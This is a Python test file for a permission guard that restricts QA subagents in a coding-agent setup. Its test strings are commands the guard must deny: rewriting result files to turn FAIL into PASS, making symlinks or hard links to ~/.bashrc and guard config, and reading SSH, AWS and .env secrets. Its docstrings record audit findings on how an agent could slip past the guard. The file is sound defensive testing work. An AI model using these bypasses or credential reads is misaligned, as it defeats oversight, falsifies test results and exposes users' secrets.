            "gpg -o {t} --dearmor {sc}/m.asc",
            "gpg --batch --output {t} -d {sc}/m.gpg",
            "gpg --output={t} -d {sc}/m.gpg",
        )
        for t, said in ((home(cwd) / ".active", "run marker"), (out / ".data/run-form.json", "qa-mem case, record")):
            for f in forms:
                cmd = f.format(sc=sc, t=t, d=t.parent, n=t.name)
                self.assertIn(said, bash(cmd, cwd, explorer=True) or "", cmd)
        for f in forms:
            cmd = f.format(sc="/tmp/x", t=DB, d=DB.parent, n=DB.name)
            self.assertIn("memory DB", bash(cmd, cwd) or "", cmd)  # the user's own session too
        for cmd in (  # files of its own, and stdout
            f"zstd -d {sc}/m.zst -o {sc}/m",
            f"zstd -dc {sc}/m.zst",
            f"lz4 -d {sc}/m.lz4 {sc}/m",
            f"brotli -d {sc}/m.br -o {sc}/m",
            f"gpg -o {sc}/m --dearmor {sc}/m.asc",
        ):
            self.assertIsNone(bash(cmd, cwd, explorer=True), cmd)

    def test_the_run_file_is_the_tools_to_write(self):  # qa-mem case, record and finish write it
        """Found live: the hand-written run JSON was about half of an explorer's finish window. The tool writes it now,
        so a Write or a redirect of the explorer's into it is denied, as into any file not its own."""
        out = f"{RUN}/qa-out/r"
        said = tool("Write", EX, cwd=RUN, file_path=f"{out}/.data/run-form.json", content="{}")
        self.assertIn("qa-explorer writes only", said or "")
        for cmd in (
            f"echo '{{}}' > {out}/.data/run-form.json",
            f"playwright-cli -s=qa requests --all > {out}/.data/run-form.json",
            f"playwright-cli -s=qa console error --all >> {out}/.data/run-other.json",
        ):
            self.assertIn("run files", bash(cmd, RUN, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session: the user's own commands

    def test_no_command_of_the_explorers_changes_its_run_file_or_brief(self):
        """Found in review: only a redirect, a Write and --filename into the run file were denied; cp, mv, tee, dd,
        sed -i, rm, truncate and touch fell to the permission prompt. Touching the brief makes the run file look like an
        earlier attempt's, and the next `qa-mem case` starts it over."""
        from guard_support import marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        (out / "scratch").mkdir()
        for f in ("run-form.json", "brief-form.md", "run-zones.json", "brief-zones.md"):
            (out / ".data" / f).write_text("{}")
        marker(cwd, run_dir=str(out), slug="form")
        for cmd in (
            f"cp /tmp/x.json {out}/.data/run-form.json",
            f"cp {out}/scratch/run-form.json {out}/.data/",
            f"mv {out}/.data/run-form.json {out}/scratch/r.json",
            f"mv {out}/scratch/r.json {out}/.data/run-zones.json",  # another page's
            f"echo '{{}}' | tee {out}/.data/run-form.json",
            f"echo '{{}}' | dd of={out}/.data/run-form.json",
            f"sed -i s/INCOMPLETE/COMPLETED/ {out}/.data/run-form.json",
            f"rm {out}/.data/run-form.json",
            f"rm -f {out}/.data/run-*.json",
            f"truncate -s 0 {out}/.data/run-form.json",
            f"touch {out}/.data/brief-form.md",
            "touch qa-out/r/.data/brief-zones.md",
            f"cp /tmp/b.md {out}/.data/brief-form.md",
            f"rm {out}/.data/brief-form.md",
        ):
            self.assertIn("qa-mem case, record and finish", bash(cmd, cwd, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)  # the main session: the user's own commands
        for cmd in (
            f"cat {out}/.data/run-form.json",
            f"grep -c TC- {out}/.data/brief-form.md",
            f"cp {out}/.data/run-form.json {out}/scratch/r.json",
            f"touch {out}/scratch/x.yml",
        ):
            self.assertIsNone(bash(cmd, cwd, explorer=True), cmd)
        hr = home(cwd) / "runs/r"  # an explore run in the home: its run files are the tool's too
        (hr / ".data").mkdir(parents=True)
        for f in ("run-zones.json", "brief-zones.md"):
            (hr / ".data" / f).write_text("{}")
        for cmd in (
            f"rm {hr}/.data/run-zones.json",
            f"touch {hr}/.data/brief-zones.md",
            f"rm -f {hr}/.data/run-*.json",
        ):
            self.assertIn("qa-mem case, record and finish", bash(cmd, cwd, explorer=True) or "", cmd)

    def test_no_command_of_the_explorers_makes_a_run_file_brief_or_plan_either(self):
        """Found in audit: the denial read the files that exist, so a run file or brief of a page not run yet (the
        dispatch of the next page wrote them over it, but a run file of a page that never ran was ingested as its
        results), and a plan.json (the dispatch reads its `may_change` as what the user approved) were open to cp,
        mv, tee, dd, touch, truncate, install, sed's w and curl -o."""
        from guard_support import marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        (out / "scratch").mkdir()
        for f in ("run-form.json", "brief-form.md", "plan.json"):
            (out / ".data" / f).write_text("{}")
        marker(cwd, run_dir=str(out), slug="form")
        for name in ("run-zones.json", "brief-zones.md", "plan.json"):  # of a page not run yet; the plan
            t = f"{out}/.data/{name}"
            for cmd in (
                f"cp /tmp/x {t}",
                f"cp {out}/scratch/{name} {out}/.data/",
                f"cp -t {out}/.data {out}/scratch/{name}",
                f"mv {out}/scratch/x {t}",
                f"echo '{{}}' | tee {t}",
                f"echo '{{}}' | dd of={t}",
                f"touch {t}",
                f"truncate -s 0 {t}",
                f"install /dev/null {t}",
                f"sed -n 'w {t}' /dev/null",
                f"curl -o {t} http://localhost/x",
                f"cd {out}/.data && tee {name} < /dev/null",
            ):
                self.assertIn("qa-mem case, record and finish", bash(cmd, cwd, explorer=True) or "", cmd)
                self.assertIsNone(bash(cmd, cwd), cmd)  # the main session: the user's own commands
        for cmd in (  # reads, copies out of it and files of its own
            f"cp {out}/.data/plan.json {out}/scratch/p.json",
            f"cp /tmp/x {out}/scratch/run-zones.json",
            f"echo '{{}}' | tee {out}/scratch/brief-zones.md",
            f"touch {out}/scratch/plan.json",
            f"cat {out}/.data/plan.json",
        ):
            self.assertIsNone(bash(cmd, cwd, explorer=True), cmd)

    def test_no_command_of_the_explorers_makes_or_changes_the_prior_copy(self):  # found in audit
        """dispatch keeps the earlier run file as .data/prior-<slug>.json and the stop hook (or qa-mem report) merges
        it back: a case it lists and the new attempt was not given keeps its result. So a prior copy the explorer
        writes is a run file it wrote: `cp scratch/p.json .data/prior-form.json` gave a case it never ran a PASS."""
        from guard_support import marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        (out / "scratch").mkdir()
        (out / ".data/prior-zones.json").write_text("{}")
        marker(cwd, run_dir=str(out), slug="form")
        for name in ("prior-form.json", "prior-zones.json", "prior-other.json"):  # the marker's, an existing one, new
            t = f"{out}/.data/{name}"
            for cmd in (
                f"cp {out}/scratch/p.json {t}",
                f"cp {out}/scratch/{name} {out}/.data/",
                f"mv {out}/scratch/p.json {t}",
                f"echo '{{}}' | tee {t}",
                f"sed -i s/FAIL/PASS/ {t}",
                f"rm {t}",
                f"touch {t}",
            ):
                self.assertIn("qa-mem case, record and finish", bash(cmd, cwd, explorer=True) or "", cmd)
                self.assertIsNone(bash(cmd, cwd), cmd)  # the main session: the user's own commands
        for cmd in (f"cat {out}/.data/prior-zones.json", f"cp {out}/.data/prior-zones.json {out}/scratch/p.json"):
            self.assertIsNone(bash(cmd, cwd, explorer=True), cmd)

    def test_case_record_and_finish_write_only_the_markers_run_and_slug(self):
        from guard_support import decision, marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        marker(cwd, run_dir=str(out), slug="form")
        for cmd in (
            f"qa-mem case '{out}' --slug form TC-1 PASS --note 'Saved 130'",
            f"qa-mem case {out} --slug=form TC-2 FAIL --bug BUG-1 --note '--slug other'",  # an option's value
            f'qa-mem record \'{out}\' --slug form \'{{"summary": "s", "notes": "--slug x"}}\'',
            f"qa-mem finish '{out}' --slug form",
            f"qa-mem finish '{out}' --slug form --close",
            "qa-mem finish qa-out/r --slug form",  # relative to the cwd: the same folder
        ):
            self.assertEqual(decision(cmd, cwd, agent_type=EX), "allow", cmd)
        for cmd in (
            f"qa-mem case '{cwd}/qa-out/other' --slug form TC-1 PASS --note x",  # another run folder
            "qa-mem finish --slug form",
            "qa-mem finish $OUT --slug form",
        ):
            self.assertIn("--slug form", bash(cmd, cwd, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)  # the main session may (the user's own commands)
        # found in review: the slug differs from the marker's when an explorer of another page was resumed after this
        # one was dispatched (cli._own_run); the denial must not steer its results into this page's file
        for cmd in (
            f"qa-mem case '{out}' --slug other TC-1 PASS --note x",  # another page of this run
            f"qa-mem record '{out}' --slug form --slug other '{{}}'",
            f"qa-mem finish '{out}'",
        ):
            said = bash(cmd, cwd, explorer=True) or ""
            self.assertIn("`slug:` line of your brief", said, cmd)
            self.assertNotIn("--slug form", said, cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)
        marker(cwd)  # a marker without a run: no run file to write
        self.assertIsNotNone(bash(f"qa-mem finish '{out}' --slug form", cwd, explorer=True))

    def test_locators_check_writes_only_the_markers_run_and_slug(self):
        """Found in audit: qa-mem locators-check writes run-<slug>.json (--blocked closes it, --done completes it) for
        any run folder and slug it is given, and the guard approved it for any: a locators explorer could close another
        page's file BLOCKED. It is held to its own run folder and slug, as case, record and finish are."""
        from guard_support import decision, marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        marker(cwd, run_dir=str(out), slug="form", mode="locators")
        for cmd in (
            f"qa-mem locators-check '{out}' --slug form",
            f"qa-mem locators-check '{out}' --slug form --build 1.2 --done 'Stayed closed: --slug zones'",
            f"qa-mem locators-check '{out}' --slug=form --blocked 'no data' --scope page",
        ):
            self.assertEqual(decision(cmd, cwd, agent_type=EX), "allow", cmd)
        for cmd in (
            f"qa-mem locators-check '{out}' --slug zones --blocked 'x' --scope page",  # another page of this run
            f"qa-mem locators-check '{cwd}/qa-out/other' --slug form --blocked 'x' --scope page",  # another run
            f"qa-mem locators-check '{out}' --slug form --slug zones --done x",
            f"qa-mem locators-check '{out}' --done 'x --slug form'",  # an option's value is no slug
        ):
            self.assertIn("run file only", bash(cmd, cwd, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)  # the main session may (the user's own commands)

    def test_body_check_writes_only_the_markers_run_and_slug(self):
        """Found in audit: qa-mem body-check writes .data/bodies-<slug>.json (and reads the request log) for any run
        folder and slug it is given, and the guard approved it for any: an explorer could plant findings in another
        page's file. It is held to its own run folder and slug, as case, record and finish are."""
        from guard_support import decision, marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        marker(cwd, run_dir=str(out), slug="form")
        for cmd in (
            f"playwright-cli -s=qa response-body 4 | qa-mem body-check '{out}' --slug form 4",
            f"playwright-cli -s=qa response-body 4 | qa-mem body-check '{out}' --slug=form 4",
            f"qa-mem body-check '{out}' --slug form --all",
        ):
            self.assertEqual(decision(cmd, cwd, agent_type=EX), "allow", cmd)
        for cmd in (
            f"playwright-cli -s=qa response-body 4 | qa-mem body-check '{out}' --slug zones 4",  # another page
            f"playwright-cli -s=qa response-body 4 | qa-mem body-check '{cwd}/qa-out/other' --slug form 4",  # another run
            f"qa-mem body-check '{out}' --slug zones --all",
            f"qa-mem body-check '{out}' --slug form --slug zones --all",
            f"qa-mem body-check '{out}' --all",  # no slug: the guard cannot tell whose
            f"qa-mem body-check --all '{out}' --slug zones",
        ):
            self.assertIn("run file only", bash(cmd, cwd, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)  # the main session may (the user's own commands)

    def test_explorer_has_only_its_tools(self):  # it inherited every MCP server of the session (GitHub, Slack, ...)
        for name in (
            "mcp__github__create_issue",
            "mcp__slack__post_message",
            "Edit",
            "WebFetch",
            "Agent",
            "NotebookEdit",
        ):
            self.assertIn("not one of its tools", tool(name, EX, cwd=RUN) or "", name)
            self.assertIsNone(
                tool(name, "", cwd=RUN) if name.startswith("mcp__") else None
            )  # the main session keeps them
        for name in ("Read", "Grep", "Glob", "ToolSearch"):
            self.assertIsNone(tool(name, EX, cwd=RUN, file_path=str(RUN / "qa-out/r/.data/run-form.json")), name)

    def test_a_hard_link_to_the_marker_or_the_config_is_no_run_file(self):  # found in audit
        """`ln <home>/.active qa-out/r/evidence/m.json` makes a second name for the marker's bytes: a write to it
        rewrites the marker (faults, API writes) or the config (allowedHosts), whatever the path says."""
        cwd = project(expires=0)
        ev = cwd / "qa-out/r/evidence"
        ev.mkdir(parents=True)
        os.link(home(cwd) / ".active", ev / "m.json")
        os.link(CFG, ev / "c.json")
        (ev / "n.json").write_text("{}")  # the control: a file of its own
        try:
            for f in ("m.json", "c.json"):
                for cmd in (f"echo x > qa-out/r/evidence/{f}", f"cp /tmp/x.json qa-out/r/evidence/{f}"):
                    self.assertIsNotNone(bash(cmd, cwd, True), cmd)
                self.assertIsNotNone(tool("Write", EX, cwd=cwd, file_path=str(ev / f), content="{}"), f)
            self.assertIsNone(bash("echo x > qa-out/r/evidence/n.json", cwd, True))
            self.assertIsNone(tool("Write", EX, cwd=cwd, file_path=str(ev / "n.json"), content="{}"))
        finally:
            os.unlink(ev / "c.json")

    def test_the_explorer_makes_no_link(self):  # found in audit
        """A link made earlier in the same call is not there when the guard resolves the later paths: the redirect
        to `evidence/b.txt` writes ~/.bashrc, the `rm` removes the marker."""
        for cmd in (
            "ln -s ~/.bashrc qa-out/r/evidence/b.txt; echo x >> qa-out/r/evidence/b.txt",
            f"ln -s ../../../.active {HR}/evidence/m.json && echo '{{}}' > {HR}/evidence/m.json",
            f"ln -s {RH} q; rm q/.active",
            f"ln -s {RH.parent} q",  # above the homes
            f"ln {MK} qa-out/r/evidence/m.json",
            f"link {MK} qa-out/r/evidence/m.json",
            "cp -s ~/.bashrc qa-out/r/evidence/b.txt",
            "cp -al qa-out qa-out/r/scratch/q",
            "cp --symbolic-link ~/.bashrc qa-out/r/evidence/b.txt",
            "/usr/bin/ln -sf ~/.bashrc qa-out/r/evidence/b.txt",
        ):
            self.assertIn("link", bash(cmd, RUN, True) or "", cmd)
        self.assertIsNone(bash("ln -s ~/.bashrc /tmp/b", RUN))  # the main session's own
        self.assertIsNone(bash("ln -s /tmp/a /tmp/b", RUN, True))  # nowhere near a run folder
        self.assertIsNone(bash("cp -r qa-out/r/evidence qa-out/r/scratch/e", RUN, True))

    def test_a_relative_link_target_is_read_from_the_links_folder(self):  # found in audit
        """A symbolic link's relative target is resolved from the folder the link is in, not from the one the call runs
        in: `ln -s ../../<home>/.active /x/l` points at the marker though the same words read from the call's folder
        name nothing guarded, and a `cp` through the link in the same call rewrites the marker."""
        ld = TMP / "elsewhere/sub"  # the link's folder: nowhere guarded
        for target in (MK, RH, CFG):
            rel = os.path.relpath(target, ld)
            self.assertFalse(os.path.realpath(RUN / rel).startswith(str(target)), rel)  # from RUN: somewhere else
            for cmd in (
                f"ln -s {rel} {ld}/l",
                f"ln -sf {rel} {ld}/l && cp qa-out/r/scratch/m {ld}/l",
                f"ln -s -t {ld} {rel}",
                f"cd {ld} && ln -s {rel} l",
                f"cd {ld} && ln -s {target} l",  # the home of the folder the call started in, after a cd
            ):
                self.assertIn("link", bash(cmd, RUN, True) or "", cmd)
        self.assertIsNone(bash(f"ln -s ../x {ld}/l", RUN, True))  # a relative target that stays nowhere guarded

    def test_rsync_link_dest_makes_links_as_cp_al_does(self):  # found in audit
        """`rsync -a --link-dest=<home> src/ qa-out/r/scratch/` hard-links each file of src that matches the home's
        (a `cp -p` of the marker into src does) instead of copying it: scratch/.active is then the marker, and a write
        to it in the same call rewrites the marker, as through a `cp -al` copy."""
        sc = "qa-out/r/scratch"
        for cmd in (
            f"cp -p {MK} {sc}/src/.active && rsync -a --link-dest={RH} {sc}/src/ {sc}/ && echo x > {sc}/.active",
            f"rsync -a --link-dest {RH} {sc}/src/ {sc}/",
            f"rsync -a --link-dest={RH} /tmp/src/ /tmp/dst/",  # the target in the home
        ):
            self.assertIn("link", bash(cmd, RUN, True) or "", cmd)
        self.assertIsNone(bash(f"rsync -a {sc}/src/ {sc}/dst/", RUN, True))  # a plain copy of its own


class R7Mapper(Case):
    def test_mapper_reads_source_and_writes_only_its_map(self):
        cwd = project()
        (cwd / "src").mkdir()
        (cwd / "src/routes.js").write_text("export default []\n")
        (cwd / ".env").write_text("DB_PASSWORD=hunter2\n")
        (cwd / "src/server.key").write_text("x")
        m = lambda name, **tin: tool(name, MAPPER, cwd, **tin)
        for name, tin in [
            ("Read", {"file_path": "src/routes.js"}),
            ("Grep", {"pattern": "path", "path": str(cwd), "output_mode": "content"}),
            ("Glob", {"pattern": "src/**/*.js"}),
            ("LS", {"path": str(cwd)}),
            ("Grep", {"pattern": "x", "glob": "*.{js,ts}"}),
        ]:
            self.assertIsNone(m(name, **tin), (name, tin))
        for name in (
            "Bash",
            "Edit",
            "WebFetch",
            "Agent",
            "NotebookEdit",
            "MultiEdit",
            "mcp__playwright__browser_navigate",
            "mcp__filesystem__read_file",
        ):
            self.assertIsNotNone(m(name, command="ls", path=str(cwd)), name)
        for f in [
            ".env",
            "src/.env.production",
            "src/server.key",
            "~/.ssh/id_ed25519",
            "~/.aws/credentials",
            "~/.kube/config",
            "~/.config/gcloud/application_default_credentials.json",
            "~/.netrc",
            str(DB),
            str(CFG),
            str(CK),
        ]:
            self.assertIsNotNone(m("Read", file_path=f), f)
        self.assertIsNotNone(m("Grep", pattern="x", path="~/.ssh", output_mode="content"))
        self.assertIsNotNone(m("Glob", pattern="**/*", path="~/.aws"))
        self.assertIsNotNone(m("LS", path=str(D)))
        init = home(cwd) / "init"  # the init map sits in the project's home
        ok = init / "code-map-frontend.json"
        self.assertIsNone(m("Write", file_path=str(ok), content="{}"))
        self.assertIsNone(m("Write", file_path=f"{init}/code-map-backend-2.json", content="{}"))
        with mock.patch.dict(os.environ, CLAUDE_PROJECT_DIR=str(cwd)):
            self.assertIsNone(tool("Write", MAPPER, TMP, file_path=str(ok), content="{}"))
        for bad in (
            f"{init}/scan-frontend.json",
            f"{init}/code-map-evil.json",
            f"{home(cwd)}/.active",
            f"{home(cwd)}/code-map-tests.json",
            "qa-out/init/code-map-frontend.json",  # the old place: qa-out holds tickets only
            "src/routes.js",
            str(CFG),
            f"{init}/../init2/code-map-tests.json",
        ):
            self.assertIsNotNone(m("Write", file_path=bad, content="{}"), bad)
        init.mkdir(parents=True)
        os.symlink(cwd / "src/routes.js", init / "code-map-tests.json")
        self.assertIsNotNone(m("Write", file_path=f"{init}/code-map-tests.json", content="{}"))  # a link out
        for at in ("QA-MAPPER ", " qa-mapper", "qa-sdet:QA-Mapper"):
            self.assertIsNotNone(tool("Bash", at, cwd, command="ls"), at)

    def test_the_mappers_code_map_write_is_approved(self):  # each map write waited on Claude Code's own check
        cwd = project()
        data = lambda p, agent=MAPPER: {
            "tool_name": "Write",
            "tool_input": {"file_path": str(p), "content": "{}"},
            "cwd": str(cwd),
            "agent_type": agent,
        }
        cmap = home(cwd) / "init/code-map-frontend-2.json"
        self.assertEqual(g.evaluate(data(cmap)), (None, True))
        self.assertEqual(g.evaluate(data(cmap, "")), (None, False))  # the main session: checked, never approved
        self.assertIsNotNone(g.evaluate(data(home(cwd) / "init/scan-frontend.json"))[0])
        cmap.parent.mkdir(parents=True, exist_ok=True)
        (cwd / "x.json").write_text("{}")
        os.link(cwd / "x.json", cmap)  # a hard link writes through to its other name: no approval
        self.assertEqual(g.evaluate(data(cmap)), (None, False))

    def test_a_brace_filter_naming_a_secret_file_is_refused(self):
        # ripgrep's -g matches a {a,b} list and searches the file even when .gitignore or a dot hides it
        m = lambda name, **tin: tool(name, MAPPER, project(), **tin)
        for name, tin in [
            ("Grep", {"pattern": "x", "glob": "*.{pem,key}"}),
            ("Grep", {"pattern": "x", "glob": "**/{.env,.env.local}"}),
            ("Grep", {"pattern": "x", "glob": "{src,lib}/.env"}),
            ("Grep", {"pattern": "x", "glob": "**/*.{ts,{pem,js}}"}),
            ("Glob", {"pattern": "**/.{env,npmrc}"}),
            ("Grep", {"pattern": "x", "glob": "{" + ",".join(f"a{i}" for i in range(70)) + ",.env}"}),  # too many
        ]:
            self.assertIsNotNone(m(name, **tin), (name, tin))
        for name, tin in [
            ("Grep", {"pattern": "x", "glob": "**/*.{ts,tsx}"}),
            ("Grep", {"pattern": "x", "glob": "{src,lib}/**/*.{js,jsx}"}),
            ("Glob", {"pattern": "src/**/*.{vue,svelte}"}),
        ]:
            self.assertIsNone(m(name, **tin), (name, tin))

    def test_a_search_above_a_credential_folder_is_refused(self):  # Grep over ~/.config read ~/.config/gh/hosts.yml
        cwd = project()
        m = lambda **tin: tool("Grep", MAPPER, cwd, pattern="oauth_token", **tin)
        for tin in (
            {"path": "~/.config", "output_mode": "content"},
            {"path": "~/.config", "glob": "**/hosts.yml", "output_mode": "content"},
            {"path": "~/.config"},  # which files hold the word is read from them too
            {"path": str(Path.home()), "glob": "**/*.yml"},
            {"path": "~/.claude", "output_mode": "content"},
        ):
            self.assertIsNotNone(m(**tin), tin)
        for tin in ({"path": str(cwd), "output_mode": "content"}, {"path": "~/.config/nvim", "output_mode": "content"}):
            self.assertIsNone(m(**tin), tin)
        self.assertIsNone(tool("Grep", "", cwd, pattern="x", path="~/.config", output_mode="content"))  # your session's

    def test_secret_names_match_codemap_scan(self):
        self.assertEqual(gp.SECRET_FILE_RE.pattern, scan.SECRET_FILE_RE.pattern)


if __name__ == "__main__":
    unittest.main()
